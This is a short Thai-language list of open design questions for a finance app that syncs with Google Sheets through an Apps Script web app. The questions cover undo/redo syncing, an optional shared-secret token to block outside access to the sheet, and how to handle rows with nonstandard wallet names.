1. **การซิงค์ Undo/Redo กับ Google Sheets (CR-005):** เมื่อเชื่อมต่อ Google Sheets อยู่ ต้องการให้ `Ctrl+Z` / `Ctrl+Y` ส่งคำสั่งลบ/เพิ่มย้อนกลับไปยัง Google Sheets อัตโนมัติ หรือให้ปิดใช้งาน Undo/Redo เมื่ออยู่ในโหมดซิงค์กับ Google Sheets (ใช้เฉพาะโหมดออฟไลน์)?
2. **การยืนยันตัวตนของ Google Apps Script Web App (CR-008):** ต้องการเพิ่ม optional shared secret (`API_TOKEN`) ใน `Code.gs` และส่งจาก frontend ผ่าน env var เพื่อกันคนภายนอกที่รู้ URL เข้ามาอ่าน/เขียนชีตหรือไม่? (ถ้าเปิดใช้ ผู้ใช้จะต้อง re-deploy `Code.gs` และตั้งค่า token เพิ่ม)
3. **การจัดการแถวที่มี `wallet` ไม่ตรง 4 ค่ามาตรฐานใน Google Sheets (CR-009):** หากมีแถวในชีตที่พิมพ์ชื่อกระเป๋าผิด ต้องการให้ตัดแถวนั้นออกตอนซิงค์ หรือ fallback เป็น `'เงินสด'` เพื่อให้ยอดรวมยังครบ?
